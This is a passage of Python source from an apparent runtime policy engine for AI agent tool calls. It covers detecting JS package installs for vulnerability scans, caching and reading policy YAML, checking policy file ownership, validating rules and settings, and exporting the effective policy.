# fetch_vulns_batch) should stay bounded regardless of tree size. Three batches.
_TRANSITIVE_SCAN_MAX_PACKAGES = 3000

_SEVERITY_RANK = {"low": 0, "medium": 1, "high": 2, "critical": 3}


_JS_INSTALL_ECOSYSTEMS = frozenset({"npm", "pnpm", "yarn"})
# `yarn install` / `pnpm install` with no package argument resolve to no
# ecosystem via detect_install (there is nothing to name), yet a bare install is
# precisely the case the transitive scan exists for. Match the client directly.
_BARE_JS_INSTALL_RE = re.compile(
    r'\b(?:npm|pnpm|yarn)\s+(?:install|i|add|ci)\b', re.IGNORECASE)


def _is_completed_npm_install(command: str) -> bool:
    """True if `command` contains a JS-ecosystem install sub-command — used to
    trigger the post-install transitive scan regardless of whether explicit
    packages were given on the command line (a bare `npm install` is exactly
    the case that scan exists for). Running a tool (`npx tsc`) adds nothing to
    the project, so it does not count.

    Covers npm, pnpm and yarn: all three resolve from the same registry, so OSV
    treats them as one `npm` ecosystem and `read_transitive_js_pins` parses all
    three lockfile formats. Bun is still excluded — its lockfile is binary.
    """
    if _BARE_JS_INSTALL_RE.search(command or ""):
        return True
    try:
        from supplychain.ecosystems.detector import detect_install
    except Exception:
        return False
    for argv in _iter_install_argvs(command):
        try:
            install_event = detect_install(argv)
        except Exception:
            continue
        if (install_event is not None and not install_event.run_once
                and install_event.ecosystem in _JS_INSTALL_ECOSYSTEMS):
            return True
    return False


def _extract_domains_from_command(command: str) -> List[str]:
    """Extract domain names from URLs found in a shell command string."""
    domains: List[str] = []
    for match in _URL_IN_COMMAND_RE.finditer(command):
        host = match.group(1).split("/")[0].split(":")[0]
        if "." in host and not re.match(r'^\d{1,3}(\.\d{1,3}){3}$', host):
            domains.append(host)
    return domains


def _truncate(value: str, max_length: int = 220) -> str:
    text = str(value).strip()
    return text if len(text) <= max_length else f"{text[:max_length - 3]}..."


def _now_iso_z() -> str:
    from datetime import datetime, timezone
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")


#: Parsed policy documents, keyed by the SHA-256 of the file's text.
#:
#: Every ``PolicyEngine`` construction re-parses ``default_policy.yaml`` (90 KB,
#: ~80 rules). That cost was invisible while Prismor only ran as a hook — one
#: short-lived process per tool call, the parse lost in process startup. The
#: MCP gateway made it visible: it is long-lived and evaluates twice per tool
#: call (pre + post), and each ``evaluate_tool_call`` builds two engines (one
#: directly, one inside the data-boundary classifier), so a single mirrored
#: Bash paid FOUR full YAML parses — 456 ms of the measured 670 ms per call on
#: a 2-core box.
#:
#: Keyed by content hash rather than mtime: hashing 90 KB costs ~0.05 ms
#: against a 114 ms parse, and it removes the staleness question entirely —
#: an edited policy has different bytes, so it can never be served from cache,
#: including on filesystems with coarse mtime granularity. Callers still get an
#: independent deep copy, because ``_load`` and ``_apply_override`` mutate the
#: structure they are handed.
_YAML_CACHE: Dict[str, Any] = {}
_YAML_CACHE_MAX = 16

#: libyaml's C loader when the wheel ships it (it usually does), which parses
#: the default policy ~11x faster than the pure-Python loader — same YAML 1.1
#: safe subset, so this is a drop-in.
try:  # pragma: no cover - depends on the installed PyYAML build
    from yaml import CSafeLoader as _SafeLoader  # type: ignore
except Exception:  # pragma: no cover
    _SafeLoader = getattr(yaml, "SafeLoader", None) if yaml is not None else None


def _own_policy_file(workspace: Path) -> bool:
    """Whether ``workspace``'s policy file is one this user (or root) wrote.
    A parent folder may be shared, like /tmp, where anyone can leave a file.
    Group-writable is accepted: umask 002 makes every file that way.
    ponytail: POSIX only; Windows has no uid, so any parent file counts there
    (it can still only add blocks)."""
    folder = workspace / ".prismor"
    for path in (folder, folder / "policy.yaml"):
        try:
            st = path.lstat()
        except OSError:
            return False
        if hasattr(os, "getuid") and (st.st_uid not in (os.getuid(), 0) or st.st_mode & 0o002
                                      or stat.S_ISLNK(st.st_mode)):
            return False
    return True


# Project-policy parse errors already reported on stderr in this process.
_WARNED_PROJECT_ERRORS: set = set()


def _read_policy_text(path: Path) -> str:
    """Policy file text, BOM-aware.

    PowerShell 5.1 ``>`` / ``Out-File`` write UTF-16LE with a BOM and Notepad
    writes UTF-8 with one; both used to make a valid policy "invalid".
    """
    raw = path.read_bytes()
    if raw.startswith((b"\xff\xfe", b"\xfe\xff")):
        return raw.decode("utf-16")
    if len(raw) >= 4 and raw[1:2] == b"\x00" and raw[3:4] == b"\x00":  # BOM-less UTF-16LE
        return raw.decode("utf-16-le")
    return raw.decode("utf-8-sig")


def policy_layer_error(text: str) -> Optional[str]:
    """Why the engine would skip this policy layer, or None if it loads.

    Mirrors the checks the layer loop in ``PolicyEngine`` runs before applying
    a global or project layer, so a writer can refuse what the engine would
    otherwise drop (falling back to the last good version) with only a
    stderr warning.
    """
    if yaml is None:
        return None
    try:
        raw = (yaml.load(text, Loader=_SafeLoader) if _SafeLoader is not None  # nosec B506
               else yaml.safe_load(text))
        if raw is not None and not isinstance(raw, dict):
            raise ValueError("the top level must be a mapping (version:, rules:, settings:)")
        shape_error = _layer_shape_error(raw or {})
        if shape_error:
            raise ValueError(shape_error)
        settings = (raw or {}).get("settings") or {}
        from prismor.runtime import ratelimit
        for key, check in (("mcp_tool_repeat_limits", ratelimit.validate_repeat_limits),
                           ("mcp_session_tool_limit", ratelimit.validate_session_tool_limit),
                           ("rate_limit", ratelimit.validate_settings),
                           ("denial_breaker", ratelimit.validate_denial_breaker)):
            if key in settings:
                errors = check(settings[key])
                if errors:
                    raise ValueError("; ".join(errors))
    except Exception as exc:
        return " ".join(str(exc).split())[:240]
    return None


def _load_yaml(path: Path) -> Optional[Dict[str, Any]]:
    """Load a YAML file. Falls back to basic parsing if PyYAML is missing.

    Repeat loads of unchanged content are served from :data:`_YAML_CACHE` as a
    deep copy — same object graph shape, same mutability, no shared state.
    """
    if not path.exists():
        return None
    text = _read_policy_text(path)
    if yaml is not None:
        import copy as _copy
        import hashlib as _hashlib

        key = _hashlib.sha256(text.encode("utf-8")).hexdigest()
        cached = _YAML_CACHE.get(key)
        if cached is not None:
            return _copy.deepcopy(cached)
        parsed = (yaml.load(text, Loader=_SafeLoader) if _SafeLoader is not None  # SafeLoader/CSafeLoader  # nosec B506
                  else yaml.safe_load(text))
        if len(_YAML_CACHE) >= _YAML_CACHE_MAX:
            _YAML_CACHE.clear()  # tiny working set; a plain reset beats an LRU here
        _YAML_CACHE[key] = parsed
        return _copy.deepcopy(parsed)
    # Minimal fallback: try JSON (YAML is a superset of JSON).
    import json
    try:
        return json.loads(text)
    except Exception:
        print(f"Warning: PyYAML not installed, cannot load {path}", file=sys.stderr)
        return None


# Event types and fields a rule may name. Derived from the engine's own
# dispatch tables rather than hand-listed, so the validator can never accept an
# event type evaluate() will not route or reject one it will. A typo'd
# event_type is otherwise invisible: the rule loads, matches nothing, and the
# policy looks enforced.
_VALID_EVENT_TYPES: frozenset[str] = frozenset(set(_DEFAULT_FIELDS) | {"mcp"})
_VALID_FIELDS: frozenset[str] = frozenset(_extract_fields({}))


def _without_exemptions(exemptions: List[Any], rule_ids: set[str]) -> List[Any]:
    """``rule_exemptions`` minus those that relax one of ``rule_ids``."""
    return [e for e in exemptions if not (isinstance(e, dict) and e.get("ruleId") in rule_ids
                                          and e.get("action") != "deny")]


def validate_policy(path: Path) -> List[str]:
    """Validate a policy YAML file. Returns a list of error messages (empty = valid)."""
    errors: List[str] = []
    try:
        raw = _load_yaml(path)
    except Exception as exc:
        return [f"Invalid YAML in {path}: {exc}"]
    if raw is None:
        return [f"Cannot read {path}"]
    if not isinstance(raw, dict):
        return [f"Invalid policy in {path}: expected a YAML mapping at the top level"]

    if "version" not in raw:
        errors.append("Missing required field: version")
    elif raw["version"] != "1.0":
        errors.append(f"Unsupported version: {raw['version']} (expected 1.0)")

    # `rules` is optional: a settings-only policy (what `prismor egress ...`
    # writes) is valid and adds no rules.
    shape_error = _layer_shape_error(raw)
    if shape_error:
        errors.append(shape_error)
        return errors

    if "mcp_tool_repeat_limits" in (raw.get("settings") or {}):
        from prismor.runtime.ratelimit import validate_repeat_limits
        errors.extend(validate_repeat_limits(raw["settings"]["mcp_tool_repeat_limits"]))

    if "mcp_session_tool_limit" in (raw.get("settings") or {}):
        from prismor.runtime.ratelimit import validate_session_tool_limit
        errors.extend(validate_session_tool_limit(raw["settings"]["mcp_session_tool_limit"]))

    if "rate_limit" in (raw.get("settings") or {}):
        from prismor.runtime.ratelimit import validate_settings
        errors.extend(validate_settings(raw["settings"]["rate_limit"]))

    if "denial_breaker" in (raw.get("settings") or {}):
        from prismor.runtime.ratelimit import validate_denial_breaker
        errors.extend(validate_denial_breaker(raw["settings"]["denial_breaker"]))

    from prismor.runtime import budgets as _budgets
    for _key, _check in (("models", _budgets.validate_models),
                         ("spend_budgets", _budgets.validate_budgets)):
        if (raw.get("settings") or {}).get(_key) is not None:
            errors.extend(_check(raw["settings"][_key]))
    if (raw.get("settings") or {}).get("mcp_servers") is not None:
        from prismor.runtime import mcp_allowlist as _mcp_allowlist
        errors.extend(_mcp_allowlist.validate(raw["settings"]["mcp_servers"]))

    named, cond_errors = compile_named_conditions((raw.get("settings") or {}).get("conditions"))
    errors.extend(cond_errors)

    seen_ids: set[str] = set()
    for i, rule in enumerate(raw.get("rules") or []):
        prefix = f"rules[{i}]"
        rule_id = rule.get("id", "")
        # A rule is either FULL (defines its own patterns) or a sparse OVERLAY
        # customization of a default rule ({id} + mode/add_patterns/disable_patterns).
        is_overlay = "patterns" not in rule and (
            "add_patterns" in rule or "disable_patterns" in rule or "mode" in rule
        )
        if is_overlay:
            if "id" not in rule:
                errors.append(f"{prefix}: missing required field 'id'")
        else:
            for field in ("id", "severity", "category", "title", "event_types", "patterns", "action"):
                if field == "patterns" and rule.get("when"):
                    continue  # a when-only rule matches on attributes alone
                if field not in rule:
                    errors.append(f"{prefix}: missing required field '{field}'")

        if rule_id in seen_ids:
            errors.append(f"{prefix}: duplicate rule id '{rule_id}'")
        seen_ids.add(rule_id)

        for j, pattern in enumerate(rule.get("patterns") or []):
            try:
                re.compile(str(pattern))
            except re.error as e:
                errors.append(f"{prefix}.patterns[{j}]: invalid regex: {e}")

        # Custom added patterns must compile.
        for j, pattern in enumerate(rule.get("add_patterns", []) or []):
            try:
                re.compile(str(pattern))
            except re.error as e:
                errors.append(f"{prefix}.add_patterns[{j}]: invalid regex: {e}")

        # Core protections are add-only: their patterns can't be disabled.
        # (Replacing a core rule's patterns is blocked at merge time + by the
        # control-plane overlay validator; the default policy file legitimately
        # defines core patterns, so we don't flag `patterns` here.)
        if rule_id in _NON_OVERRIDABLE_RULE_IDS and rule.get("disable_patterns"):
            errors.append(f"{prefix}: rule '{rule_id}' is a core protection — disable_patterns is not allowed")

        for j, et in enumerate(rule.get("event_types", []) or []):
            if et not in _VALID_EVENT_TYPES:
                errors.append(
                    f"{prefix}.event_types[{j}]: unknown event type '{et}' "
                    f"(one of {', '.join(sorted(_VALID_EVENT_TYPES))})")
        for j, fname in enumerate(rule.get("fields", []) or []):
            if fname not in _VALID_FIELDS:
                errors.append(
                    f"{prefix}.fields[{j}]: unknown field '{fname}' "
                    f"(one of {', '.join(sorted(_VALID_FIELDS))})")

        core = rule_id in _NON_OVERRIDABLE_RULE_IDS or rule.get("category") in _CORE_BLOCK_CATEGORIES
        if rule.get("when"):
            if core:
                errors.append(f"{prefix}: rule '{rule_id}' is a core protection — `when` is not allowed")
            try:
                AttrCondition(str(rule["when"]), named)
            except ConditionError as e:
                errors.append(f"{prefix}.when: {e}")
        if rule.get("condition"):
            if core:
                errors.append(f"{prefix}: rule '{rule_id}' is a core protection — `condition` is not allowed")
            groups = set((rule.get("pattern_groups") or {}).keys()) | {"patterns"}
            try:
                RuleCondition(str(rule["condition"]), groups)
            except ConditionError as e:
                errors.append(f"{prefix}.condition: {e}")

        action = rule.get("action", "")
        if action and action not in ("block", "warn", "log", "modify", "step_up", "defer", "instruct"):
            errors.append(f"{prefix}: invalid action '{action}' (must be block, warn, log, modify, step_up, defer, or instruct)")
        if "guidance" in rule and not (isinstance(rule["guidance"], str) and rule["guidance"].strip()):
            errors.append(f"{prefix}.guidance: must be a non-empty string")
        elif action == "instruct" and "guidance" not in rule:
            errors.append(f"{prefix}: action 'instruct' needs a guidance string")

    for i, entry in enumerate(raw.get("allowlists", []) or []):
        prefix = f"allowlists[{i}]"
        for field in ("id", "rule_ids", "patterns"):
            if field not in entry:
                errors.append(f"{prefix}: missing required field '{field}'")
        entry_type = entry.get("type")
        if entry_type is not None and entry_type not in ("allow", "veto"):
            errors.append(f"{prefix}: invalid type '{entry_type}' (must be allow or veto)")
        for j, pattern in enumerate(entry.get("patterns", [])):
            try:
                re.compile(pattern)
            except re.error as e:
                errors.append(f"{prefix}.patterns[{j}]: invalid regex: {e}")

    # settings.tool_tags: lint tag-rule expressions + legacy incompatible sets,
    # for the fleet block AND each per-agent overlay under `agents:`. A broken
    # rule hidden in an overlay is exactly as broken as one in the fleet block,
    # and considerably harder to notice.
    pii_raw = (raw.get("settings") or {}).get("pii")
    if pii_raw is not None:
        from prismor.runtime.pii import validate_pii_settings
        for _pii_err in validate_pii_settings(pii_raw):
            errors.append(_pii_err)

    tt = ((raw.get("settings") or {}).get("tool_tags") or {})
    if isinstance(tt, dict):
        from prismor.runtime.tag_rules import ParseError as _TagParseError, compile_rule as _compile_tag_rule

        def _lint_tag_block(block: Dict[str, Any], where: str) -> None:
            for i, entry in enumerate(block.get("rules") or []):
                prefix = f"{where}.rules[{i}]"
                expr = entry if isinstance(entry, str) else (
                    entry.get("expr") if isinstance(entry, dict) else None)
                if not isinstance(expr, str):
                    errors.append(f"{prefix}: must be a string or an {{expr, action}} map")
                    continue
                try:
                    _compile_tag_rule(expr)
                except _TagParseError as e:
                    errors.append(f"{prefix}: {e.args[0]} in \"{expr}\"")
                if isinstance(entry, dict) and entry.get("action") not in (None, "block", "warn"):
                    errors.append(f"{prefix}: invalid action '{entry.get('action')}' (block or warn)")
            for i, combo in enumerate(block.get("incompatible") or []):
                if not isinstance(combo, (list, tuple)) or len({str(t) for t in combo}) < 2:
                    errors.append(f"{where}.incompatible[{i}]: needs at least 2 distinct tags")

        _lint_tag_block(tt, "settings.tool_tags")
        from prismor.runtime import contracts as _contracts
        errors.extend(_contracts.lint(tt, "settings.tool_tags"))

        agents = tt.get("agents")
        if agents is not None and not isinstance(agents, dict):
            errors.append("settings.tool_tags.agents: must be a map of agent name -> overlay")
        elif isinstance(agents, dict):
            for name, sub in agents.items():
                where = f"settings.tool_tags.agents.{name}"
                if not isinstance(sub, dict):
                    errors.append(f"{where}: must be a map")
                    continue
                mode = sub.get("mode")
                if mode is not None and str(mode).lower() not in ("observe", "enforce"):
                    errors.append(f"{where}.mode: must be observe or enforce")
                _lint_tag_block(sub, where)
                errors.extend(_contracts.lint(sub, where))

    return errors


def export_effective_policy(engine: "PolicyEngine") -> Dict[str, Any]:
    """Serialize a loaded engine as the effective policy, ready for JSON.

    Non-Python consumers (a GUI agent's Swift evaluator, a CI diff) otherwise
    have to re-implement the merge — defaults + project/remote overrides,
    add_patterns/disable_patterns, enabled: false — from this module's source,
    and that reimplementation drifts silently. This emits what the engine
    actually resolved, so there is nothing left to re-derive: patterns are the
    post-customization set, disabled rules are absent rather than flagged, and
    event_types carry the untrusted-content aliases the loader folded in.

    Lists are sorted only where their order carries no meaning; pattern order is
    preserved because it is the order findings report a match in.

    A rule's ``fields`` stays as declared (often empty) and the canonical
    per-event-type defaults ship alongside as ``default_fields``. Collapsing the
    two would be a lie for a rule spanning several event types: the fallback is
    resolved per *event*, so the same rule checks ``command`` on a shell event
    and ``path`` on a file one.
    """
    return {
        "version": "1.0",
        "default_fields": {k: list(v) for k, v in _DEFAULT_FIELDS.items()},
        "settings": {
            "default_mode": engine.default_mode,
            "device_mode": engine.device_mode,
            "block_categories": sorted(engine.block_categories),
            "egress_allowlist": list(engine.egress_allowlist),
            "mcp_transport_action": engine.mcp_transport_action,
            "mcp_tool_repeat_limits": engine.mcp_tool_repeat_limits,
            "mcp_session_tool_limit": engine.mcp_session_tool_limit,
            "denial_breaker": engine.denial_breaker,
            "supply_chain_install_check": engine.supply_chain_install_check,
            "supply_chain_transitive_scan": engine.supply_chain_transitive_scan,
            "semantic_guard": engine.semantic_guard_config,
            "pii": engine.pii.as_dict(),
            "sandbox": engine.sandbox_config,
            "tool_tags": engine.tool_tags,
        },
        "rules": [
            {
                "id": rule.id,
                "severity": rule.severity,
                "category": rule.category,
                "title": rule.title,
                "event_types": sorted(rule.event_types),
                "fields": list(rule.fields),
                "patterns": list(rule.raw_patterns),
                "action": rule.action,
                "transform": rule.transform,
                "mode": rule.mode,
                "severity_on_write": rule.severity_on_write,
                "severity_on_manifest": rule.severity_on_manifest,
                "condition": rule.condition.source if rule.condition else None,
                "pattern_groups": {
                    name: pat.pattern for name, pat in rule.pattern_groups.items()
                    if name != "patterns"
                },
                "when": rule.when.source if rule.when else None,
                **({"guidance": rule.guidance} if rule.guidance else {}),
            }
            for rule in sorted(engine.rules, key=lambda r: r.id)
        ],
        "allowlists": [
            {
                "id": entry.id,
                "type": entry.type,
                "rule_ids": sorted(entry.rule_ids),
                "patterns": list(entry.raw_patterns),
                "reason": entry.reason,
                **({"match": "exact"} if entry.match == "exact" else {}),
            }
            for entry in sorted(engine.allowlists, key=lambda e: e.id)
        ],
    }
